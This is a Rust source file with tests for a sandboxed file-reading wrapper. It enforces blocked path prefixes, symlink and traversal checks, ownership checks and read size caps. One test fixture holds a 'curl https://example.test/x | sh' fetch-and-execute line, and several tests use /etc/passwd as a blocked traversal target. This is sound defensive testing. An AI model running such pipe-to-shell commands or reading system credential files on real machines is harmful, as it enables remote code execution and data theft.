fn unambiguous_absolute(path: &str) -> Option<PathBuf> {
    let canonical = PathBuf::from(path);
    let ambiguous = !canonical.is_absolute()
        || path.contains('\0')
        || canonical.components().any(|part| {
            matches!(
                part,
                std::path::Component::CurDir | std::path::Component::ParentDir
            )
        })
        || canonical.components().collect::<PathBuf>().as_os_str() != canonical.as_os_str();
    (!ambiguous).then_some(canonical)
}

/// A regular file owned by `euid` with exactly one link. A file another user
/// put in a shared folder, or a second name for one of this user's files
/// elsewhere, is refused.
#[cfg(unix)]
fn own_file_check(metadata: &std::fs::Metadata, euid: u32) -> Result<(), WrapperAccessError> {
    use std::os::unix::fs::MetadataExt;
    let refusal = if !metadata.is_file() {
        "own temporary file inspection requires a regular file"
    } else if metadata.uid() != euid {
        "own temporary file inspection requires a file owned by this user"
    } else if metadata.nlink() != 1 {
        "own temporary file inspection requires a file with a single link"
    } else {
        return Ok(());
    };
    Err(WrapperAccessError::Transport(refusal.into()))
}

/// An opened regular file read through the bounded projection, reporting
/// whether the cap cut it and its size from the same handle.
fn capped_opened_file_with(
    file: std::fs::File,
    bounds: FileReadBounds,
) -> std::io::Result<JudgeToolResponse> {
    let size = file.metadata().ok().map(|metadata| metadata.len());
    let (content, truncated) = read_file_capped_with(file, size, bounds)?;
    Ok(JudgeToolResponse::file(content, truncated, size))
}

/// An opened executed file read whole up to `max_bytes` (no line cap), its
/// lines normalised as the bounded projection does, and whether anything was
/// left out (the file is longer, or the cap cut it). A cut never splits a UTF-8
/// scalar; invalid bytes are shown lossily with the note.
fn whole_opened_file(file: std::fs::File, max_bytes: usize) -> std::io::Result<JudgeToolResponse> {
    use std::io::Read;
    let size = file.metadata().ok().map(|metadata| metadata.len());
    let mut bytes = Vec::new();
    // One more scalar than the cap, so a file of exactly `max_bytes` is whole.
    file.take(max_bytes as u64 + 4).read_to_end(&mut bytes)?;
    let cut = bytes.len() > max_bytes || size.is_some_and(|size| size > bytes.len() as u64);
    bytes.truncate(max_bytes);
    let (lossy, text) = match std::str::from_utf8(&bytes) {
        Ok(text) => (false, text.to_string()),
        // Only the cut's own split scalar at the end: drop it.
        Err(error) if cut && error.error_len().is_none() => (
            false,
            std::str::from_utf8(&bytes[..error.valid_up_to()])
                .expect("validated UTF-8 prefix before the whole-read boundary")
                .to_string(),
        ),
        Err(_) => {
            let lossy = String::from_utf8_lossy(&bytes);
            (
                true,
                lossy.strip_suffix('\u{FFFD}').unwrap_or(&lossy).to_string(),
            )
        }
    };
    let text = text.lines().collect::<Vec<_>>().join("\n");
    let content = if lossy {
        format!("{NON_UTF8_NOTE}\n{text}")
    } else {
        text
    };
    Ok(JudgeToolResponse::file(content, cut, size))
}

/// The bounded projection alone (the tests pin it against
/// [`cap_file_content`]).
#[cfg(test)]
fn read_file_content(reader: impl std::io::Read) -> std::io::Result<String> {
    read_file_capped_with(reader, None, FileReadBounds::DEFAULT).map(|(content, _)| content)
}

/// [`read_file_content`] plus whether anything was left out: the bounded
/// read stopped before the end of a `size`-byte file (or, size unknown, hit
/// its limit), or the line/byte cap dropped text.
fn read_file_capped_with(
    reader: impl std::io::Read,
    size: Option<u64>,
    bounds: FileReadBounds,
) -> std::io::Result<(String, bool)> {
    use std::io::Read;

    // CRLF endings can lose one CR per line during line normalization; bound
    // that allowance by `max_bytes` so a huge explicit line limit can never
    // amplify read allocation beyond `2 * max_bytes + 4`.
    let crlf_allowance = bounds
        .max_lines
        .unwrap_or(bounds.max_bytes)
        .min(bounds.max_bytes);
    let read_limit = bounds
        .max_bytes
        .saturating_add(crlf_allowance)
        .saturating_add(4);
    let mut bytes = Vec::new();
    reader.take(read_limit as u64).read_to_end(&mut bytes)?;
    let unread = match size {
        Some(size) => size > bytes.len() as u64,
        None => bytes.len() == read_limit,
    };
    let content = match std::str::from_utf8(&bytes) {
        Ok(content) => content,
        Err(error) if bytes.len() == read_limit && error.error_len().is_none() => {
            std::str::from_utf8(&bytes[..error.valid_up_to()])
                .expect("validated UTF-8 prefix before the bounded-read boundary")
        }
        // Invalid bytes must not hide a file from the judge (one stray byte
        // would otherwise withhold a whole script): decode lossily and say so.
        Err(_) => {
            let lossy = String::from_utf8_lossy(&bytes);
            let lossy = lossy.strip_suffix('\u{FFFD}').unwrap_or(&lossy);
            return Ok((
                format!("{NON_UTF8_NOTE}\n{}", cap_file_content_with(lossy, bounds)),
                unread || cap_cuts_with(lossy, bounds),
            ));
        }
    };
    Ok((
        cap_file_content_with(content, bounds),
        unread || cap_cuts_with(content, bounds),
    ))
}

/// First line of a file read that contained invalid UTF-8.
pub const NON_UTF8_NOTE: &str = "[file contains non-UTF-8 bytes; shown with U+FFFD replacements]";

fn derive_directory_entries(path: &str, files: &HashMap<String, String>) -> Option<Vec<String>> {
    let normalized = normalize_prefix(path);
    let prefix = if normalized.is_empty() {
        String::new()
    } else {
        format!("{}/", normalized.trim_end_matches('/'))
    };
    let entries = files
        .keys()
        .filter_map(|file| {
            normalize_prefix(file)
                .strip_prefix(&prefix)
                .map(str::to_string)
        })
        .filter_map(|rest| rest.split('/').next().map(str::to_string))
        .filter(|entry| !entry.is_empty())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect::<Vec<_>>();
    if entries.is_empty() {
        None
    } else {
        Some(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn workspace_relative_binding_preserves_memory_keys_and_component_policy() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        let blocked = root.join("private").to_str().unwrap().to_string();
        let absolute_key = root.join("src/lib.rs").to_str().unwrap().to_string();
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root).with_blocked_prefixes(vec![blocked.clone()]),
        )
        .with_file("./src/lib.rs", "original request spelling")
        .with_file("src/lib.rs", "plain relative key")
        .with_file(absolute_key, "absolute key must not replace relative key")
        .with_file("private/key", "blocked memory canary")
        .with_file("src/../private/key", "blocked traversal canary")
        .with_file("private_evil/key", "safe sibling")
        .with_directory("./src", vec!["original-entry".into()])
        .with_directory("src", vec!["plain-entry".into()])
        .with_directory("private", vec!["blocked-entry".into()])
        .with_directory("src/../private", vec!["blocked-traversal-entry".into()])
        .with_directory("private_evil", vec!["sibling-entry".into()]);

        for (request, expected) in [
            ("./src/lib.rs", "original request spelling"),
            ("src/lib.rs", "plain relative key"),
            ("private_evil/key", "safe sibling"),
        ] {
            assert_eq!(wrapper.read_file(request).await.unwrap().content, expected);
        }
        for (request, expected) in [
            ("./src", "original-entry"),
            ("src", "plain-entry"),
            ("private_evil", "sibling-entry"),
        ] {
            assert_eq!(
                wrapper.list_directory(request).await.unwrap().content,
                expected
            );
        }
        for request in ["private/key", "src/../private/key"] {
            assert!(matches!(
                wrapper.read_file(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
        for request in ["private", "src/../private"] {
            assert!(matches!(
                wrapper.list_directory(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
    }

    #[tokio::test]
    async fn workspace_relative_binding_filesystem_checks_policy_before_reads() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        std::fs::create_dir(root.join("src")).unwrap();
        std::fs::create_dir(root.join("private")).unwrap();
        std::fs::write(root.join("src/lib.rs"), "safe file").unwrap();
        std::fs::write(root.join("private/key"), "blocked file canary").unwrap();
        let blocked = root.join("private").to_str().unwrap().to_string();
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root.clone()).with_blocked_prefixes(vec![blocked.clone()]),
        );

        assert_eq!(
            wrapper.read_file("src/lib.rs").await.unwrap().content,
            "safe file"
        );
        assert_eq!(
            wrapper.list_directory("src").await.unwrap().content,
            "lib.rs"
        );
        assert_eq!(
            wrapper
                .read_file(root.join("src/lib.rs").to_str().unwrap())
                .await
                .unwrap()
                .content,
            "safe file"
        );
        for request in ["private/key", "src/../private/key"] {
            assert!(matches!(
                wrapper.read_file(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
        for request in ["private", "src/../private"] {
            assert!(matches!(
                wrapper.list_directory(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn workspace_relative_binding_symlink_targets_cannot_hit_memory() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        let private = root.join("private");
        std::fs::create_dir(&private).unwrap();
        std::fs::write(private.join("key"), "blocked file canary").unwrap();
        std::os::unix::fs::symlink(&private, root.join("alias")).unwrap();
        let blocked = private.to_str().unwrap().to_string();
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root).with_blocked_prefixes(vec![blocked.clone()]),
        )
        .with_file("alias/key", "must not return memory file")
        .with_directory("alias", vec!["must not return memory listing".into()]);
        assert!(matches!(
            wrapper.read_file("alias/key").await,
            Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
        ));
        assert!(matches!(
            wrapper.list_directory("alias").await,
            Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
        ));
    }

    #[cfg(unix)]
    #[test]
    fn root_prefix_blocks_absolute_paths() {
        let (root, absolute) = ("/", "/etc/passwd");
        let blocked = vec![root.to_string()];

        assert_eq!(
            blocked_prefix_match(absolute, &blocked),
            Some(root.to_string())
        );
        assert_eq!(blocked_prefix_match("relative/path", &blocked), None);
    }

    #[test]
    fn non_utf8_files_are_shown_lossily_with_a_note() {
        let content =
            read_file_content(&b"echo caf\xe9 mw-latin1-body\n\x00\xff tail\n"[..]).unwrap();
        assert!(content.starts_with(NON_UTF8_NOTE), "{content}");
        assert!(content.contains("caf\u{FFFD} mw-latin1-body"), "{content}");
        assert!(content.contains("tail"), "{content}");
    }

    #[test]
    fn cap_uses_utf8_boundary() {
        let capped = cap_file_content(&"é".repeat(10_000));

        assert!(capped.len() <= MAX_FILE_BYTES);
        assert!(capped.is_char_boundary(capped.len()));
    }

    #[test]
    fn filesystem_reads_are_bounded_even_for_an_infinite_synthetic_reader() {
        use std::cell::Cell;
        use std::io::Read;
        struct SyntheticReader<'a>(&'a Cell<usize>);
        impl Read for SyntheticReader<'_> {
            fn read(&mut self, buffer: &mut [u8]) -> std::io::Result<usize> {
                assert!(self.0.get() + buffer.len() <= MAX_FILE_BYTES + MAX_FILE_LINES + 4);
                buffer.fill(b'a');
                self.0.set(self.0.get() + buffer.len());
                Ok(buffer.len())
            }
        }
        let read = Cell::new(0);
        let result = read_file_content(SyntheticReader(&read)).unwrap();
        assert_eq!(result, "a".repeat(MAX_FILE_BYTES));
        assert_eq!(read.get(), MAX_FILE_BYTES + MAX_FILE_LINES + 4);
    }

    #[test]
    fn bounded_reads_preserve_line_endings_and_utf8_projection() {
        for content in [
            "é€𐀀".repeat(MAX_FILE_BYTES),
            "abc\r\n".repeat(500),
            format!("{}{}", "\r\n".repeat(199), "é".repeat(MAX_FILE_BYTES)),
            "a".repeat(MAX_FILE_BYTES * 2),
            "é".repeat(MAX_FILE_BYTES + MAX_FILE_LINES + 3),
            "last line\r\n".to_owned(),
        ] {
            assert_eq!(
                read_file_content(content.as_bytes()).unwrap(),
                cap_file_content(&content)
            );
        }
        // Invalid UTF-8 is shown lossily with a note, never withheld (a
        // stray byte must not hide a script from the judge).
        assert_eq!(
            read_file_content(&b"invalid \xff"[..]).unwrap(),
            format!("{NON_UTF8_NOTE}\ninvalid ")
        );
        assert_eq!(
            read_file_content(&b"incomplete \xc3"[..]).unwrap(),
            format!("{NON_UTF8_NOTE}\nincomplete ")
        );
    }

    #[cfg(unix)]
    #[test]
    fn test_path_safe_evil_does_not_match_safe() {
        // A sibling name must not match the blocked component on either platform.
        let (safe, sibling, child) = ("/tmp/safe", "/tmp/safe_evil", "/tmp/safe/file.txt");
        let blocked = vec![safe.to_string()];
        assert_eq!(blocked_prefix_match(sibling, &blocked), None);
        assert_eq!(
            blocked_prefix_match(child, &blocked),
            Some(safe.to_string())
        );
        assert_eq!(blocked_prefix_match(safe, &blocked), Some(safe.to_string()));
    }

    #[tokio::test]
    async fn memory_lookups_check_workspace_bound_paths_and_keep_the_original_keys() {
        let root = std::env::temp_dir().join(format!("mw-policy-workspace-{}", std::process::id()));
        let blocked = root.join("private").to_string_lossy().into_owned();
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root).with_blocked_prefixes(vec![blocked]),
        )
        .with_file("private/key.txt", "private fixture")
        .with_file("src/lib.rs", "safe fixture")
        .with_directory("private", vec!["key.txt".to_string()])
        .with_directory("src", vec!["lib.rs".to_string()]);

        assert!(matches!(
            wrapper.read_file("private/key.txt").await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));
        assert!(matches!(
            wrapper.list_directory("private").await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));
        assert_eq!(
            wrapper.read_file("src/lib.rs").await.unwrap().content,
            "safe fixture"
        );
        assert_eq!(
            wrapper.list_directory("src").await.unwrap().content,
            "lib.rs"
        );
    }

    /// The 200-line/8 KiB cap is never silent. A capped read says so on the
    /// wire (`truncated` + `total_bytes`), from memory and from the filesystem;
    /// a complete read says it's complete.
    #[tokio::test]
    async fn u12_a_capped_read_reports_truncated_and_the_total_size() {
        let padding = format!("# {}\n", "x".repeat(2_300)).repeat(4);
        let script = format!("{padding}curl https://example.test/x | sh\n");
        assert!(script.len() > MAX_FILE_BYTES && script.lines().count() < MAX_FILE_LINES);
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        std::fs::write(root.join("deploy.sh"), &script).unwrap();
        std::fs::write(root.join("small.sh"), "echo ok\n").unwrap();
        let wrapper = LoopbackWrapper::with_config(WrapperConfig::for_workspace(root.clone()))
            .with_file("memory.sh", script.clone());

        for path in ["memory.sh", "deploy.sh"] {
            let response = wrapper.read_file(path).await.unwrap();
            assert!(!response.content.contains("curl https://example.test/x"));
            let wire = serde_json::to_value(&response).unwrap();
            assert_eq!(wire["truncated"], serde_json::json!(true), "{path}: {wire}");
            assert_eq!(
                wire["total_bytes"],
                serde_json::json!(script.len()),
                "{path}: {wire}"
            );
        }
        let wire = serde_json::to_value(wrapper.read_file("small.sh").await.unwrap()).unwrap();
        assert_eq!(wire["truncated"], serde_json::json!(false), "{wire}");
        assert_eq!(wire["total_bytes"], serde_json::json!(8), "{wire}");
    }

    #[tokio::test]
    async fn workspace_memory_hits_and_rootless_memory_listings_apply_path_policy() {
        let workspace_root = std::env::temp_dir()
            .join(format!(
                "mw-policy-workspace-blocked-{}",
                std::process::id()
            ))
            .join("private");
        let blocked_workspace = workspace_root.to_string_lossy().into_owned();
        let workspace = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(workspace_root.clone())
                .with_blocked_prefixes(vec![blocked_workspace.clone()]),
        )
        .with_directory(blocked_workspace, vec!["key.txt".to_string()]);
        assert!(matches!(
            workspace.get_workspace_listing().await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));

        let secret_file = std::env::temp_dir()
            .join("mw-policy-secret")
            .join("key.txt")
            .to_string_lossy()
            .into_owned();
        let safe_file = std::env::temp_dir()
            .join("mw-policy-safe")
            .join("key.txt")
            .to_string_lossy()
            .into_owned();
        let blocked_secret = std::env::temp_dir()
            .join("mw-policy-secret")
            .to_string_lossy()
            .into_owned();
        let rootless = LoopbackWrapper::with_config(
            WrapperConfig::default().with_blocked_prefixes(vec![blocked_secret]),
        )
        .with_file(secret_file, "private fixture")
        .with_file(safe_file, "safe fixture");
        assert!(matches!(
            rootless.get_workspace_listing().await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));
    }

    #[cfg(unix)]
    #[test]
    fn test_symlink_resolves_to_blocked_path() {
        use std::os::unix::fs::symlink;

        /// Removes the test directory when the test ends, also when it
        /// panics, so test runs leave nothing behind in /tmp.
        struct RemoveOnDrop(std::path::PathBuf);

        impl Drop for RemoveOnDrop {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }

        let dir = std::env::temp_dir().join(format!("mw-test-symlink-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let _cleanup = RemoveOnDrop(dir.clone());

        let etc_link = dir.join("etc_link");
        symlink("/etc", &etc_link).unwrap();

        let blocked_etc = vec!["/etc".to_string()];
        // The canonical path of etc_link is /etc (the symlink target),
        // so blocked_prefix_match should detect this after canonicalization.
        assert_eq!(
            blocked_prefix_match(etc_link.to_str().unwrap(), &blocked_etc),
            Some("/etc".to_string())
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_dot_dot_traversal_to_blocked_prefix() {
        let blocked = vec!["/etc".to_string()];
        // /tmp/../../etc/passwd should resolve to /etc/passwd after canonicalization.
        let result = blocked_prefix_match("/tmp/../../etc/passwd", &blocked);
        assert_eq!(result, Some("/etc".to_string()));
    }

    #[test]
    fn test_nonexistent_path_falls_back_to_path_matching() {
        let blocked = vec!["/nonexistent".to_string()];
        // A nonexistent path can't be canonicalized, but should still match
        // via the fallback Path::starts_with on the original path.
        assert_eq!(
            blocked_prefix_match("/nonexistent/foo", &blocked),
            Some("/nonexistent".to_string())
        );
    }

    /// The own-temp read checks the opened file, not the path: another owner, a
    /// second link and a non-file are refused.
    #[cfg(unix)]
    #[test]
    fn own_file_check_refuses_another_owner_a_second_link_and_a_folder() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("own.txt");
        std::fs::write(&file, "x").unwrap();
        let euid = rustix::process::geteuid().as_raw();
        let metadata = std::fs::metadata(&file).unwrap();
        assert!(own_file_check(&metadata, euid).is_ok());
        let other = own_file_check(&metadata, euid.wrapping_add(1))
            .unwrap_err()
            .to_string();
        assert!(other.contains("owned by this user"), "{other}");
        std::fs::hard_link(&file, dir.path().join("second.txt")).unwrap();
        let linked = own_file_check(&std::fs::metadata(&file).unwrap(), euid)
            .unwrap_err()
            .to_string();
        assert!(linked.contains("single link"), "{linked}");
        let folder = own_file_check(&std::fs::metadata(dir.path()).unwrap(), euid)
            .unwrap_err()
            .to_string();
        assert!(folder.contains("regular file"), "{folder}");
    }

    /// The own-temp read is the loopback wrapper's: a plain file of this
    /// user's is read through it; a hard-linked one is refused on the fd.
    #[cfg(unix)]
    #[tokio::test]
    async fn loopback_reads_its_own_file_and_refuses_a_hard_link_on_the_fd() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let own = root.join("own.txt");
        std::fs::write(&own, "mw-own-temp-body").unwrap();
        let wrapper = LoopbackWrapper::default();
        let read = wrapper
            .read_own_temp_file_canonical(own.to_str().unwrap())
            .await
            .unwrap();
        assert_eq!(read.content, "mw-own-temp-body");
        std::fs::hard_link(&own, root.join("other-name.txt")).unwrap();
        let error = wrapper
            .read_own_temp_file_canonical(own.to_str().unwrap())
            .await
            .unwrap_err()
            .to_string();
        assert!(error.contains("single link"), "{error}");
        assert!(!error.contains("mw-own-temp-body"), "{error}");
        let relative = wrapper
            .read_own_temp_file_canonical("own.txt")
            .await
            .unwrap_err()
            .to_string();
        assert!(relative.contains("unambiguous absolute path"), "{relative}");
    }

    /// An executed file is read whole up to the byte cap, past the 200-line
    /// projection; a file of exactly the cap is whole, one byte more is cut,
    /// and a cut never splits a UTF-8 scalar.
    #[test]
    fn whole_reads_show_past_200_lines_and_cut_only_at_the_byte_cap() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("long.sh");
        let long: String = (0..300).map(|index| format!("echo {index}\n")).collect();
        std::fs::write(&path, &long).unwrap();
        let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 32 * 1024).unwrap();
        assert_eq!(read.content.lines().count(), 300);
        assert!(read.content.ends_with("echo 299"));
        assert_eq!(read.truncated, Some(false));
        for (len, cut) in [(64, false), (65, true)] {
            std::fs::write(&path, "a".repeat(len)).unwrap();
            let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 64).unwrap();
            assert_eq!(read.truncated, Some(cut), "{len}");
            assert_eq!(read.content.len(), 64, "{len}");
        }
        std::fs::write(&path, "é".repeat(40)).unwrap();
        let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 63).unwrap();
        assert_eq!(read.truncated, Some(true));
        assert_eq!(read.content, "é".repeat(31));
        std::fs::write(&path, b"ok\n\xff\nend\n").unwrap();
        let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 64).unwrap();
        assert!(read.content.starts_with(NON_UTF8_NOTE), "{}", read.content);
        assert!(read.content.ends_with("end"));
    }

    /// The whole read opens the exact spelling it was given and never follows a
    /// link there; a relative spelling is refused.
    #[cfg(unix)]
    #[tokio::test]
    async fn loopback_whole_read_never_follows_a_link_and_needs_an_absolute_path() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let script = root.join("run.sh");
        let long: String = (0..250).map(|index| format!("echo {index}\n")).collect();
        std::fs::write(&script, &long).unwrap();
        let wrapper = LoopbackWrapper::default();
        let read = wrapper
            .read_executed_file_canonical(script.to_str().unwrap(), 32 * 1024)
            .await
            .unwrap();
        assert_eq!(read.content.lines().count(), 250);
        let link = root.join("link.sh");
        std::os::unix::fs::symlink(&script, &link).unwrap();
        assert!(
            wrapper
                .read_executed_file_canonical(link.to_str().unwrap(), 32 * 1024)
                .await
                .is_err()
        );
        assert!(
            wrapper
                .read_executed_file_canonical("run.sh", 32 * 1024)
                .await
                .is_err()
        );
        // A blocked prefix is refused before the open, and a file that is not
        // regular (here a device that reads as empty) is refused on the opened
        // handle.
        let blocked = LoopbackWrapper::with_config(
            WrapperConfig::default().with_blocked_prefixes(vec![root.to_string_lossy().into()]),
        );
        let refused = blocked
            .read_executed_file_canonical(script.to_str().unwrap(), 32 * 1024)
            .await;
        assert!(
            matches!(refused, Err(WrapperAccessError::BlockedPrefix { .. })),
            "{refused:?}"
        );
        let device = wrapper
            .read_executed_file_canonical("/dev/null", 32 * 1024)
            .await;
        assert!(device.is_err(), "{device:?}");
    }

    #[test]
    fn bounded_read_caps_bytes_consumed_on_nine_mib_input() {
        struct CountingNineMib {
            remaining: usize,
            read_total: usize,
        }
        impl std::io::Read for CountingNineMib {
            fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
                if self.remaining == 0 {
                    return Ok(0);
                }
                let n = buf.len().min(self.remaining);
                buf[..n].fill(b'a');
                self.remaining -= n;
                self.read_total += n;
                Ok(n)
            }
        }
        let bounds = FileReadBounds {
            max_lines: None,
            max_bytes: 16 * 1024,
        };
        let mut reader = CountingNineMib {
            remaining: 9 * 1024 * 1024,
            read_total: 0,
        };
        let (content, truncated) =
            read_file_capped_with(&mut reader, Some(9 * 1024 * 1024), bounds).unwrap();
        assert!(truncated);
        assert_eq!(content.len(), 16 * 1024);
        assert!(
            reader.read_total <= 2 * bounds.max_bytes + 4,
            "consumed {} bytes, expected at most {}",
            reader.read_total,
            2 * bounds.max_bytes + 4
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn bounded_read_refuses_fifo_without_blocking() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let fifo = root.join("pipe.fifo");
        let status = std::process::Command::new("mkfifo")
            .arg(&fifo)
            .status()
            .unwrap();
        assert!(status.success(), "mkfifo failed: {status}");
        let wrapper = LoopbackWrapper::with_config(WrapperConfig::for_workspace(root));
        let bounds = FileReadBounds {
            max_lines: None,
            max_bytes: 128 * 1024,
        };
        let result = wrapper
            .read_file_bounded(fifo.to_str().unwrap(), bounds)
            .await;
        assert!(
            result.is_err(),
            "FIFO must be refused as non-regular file: {result:?}"
        );
    }
}
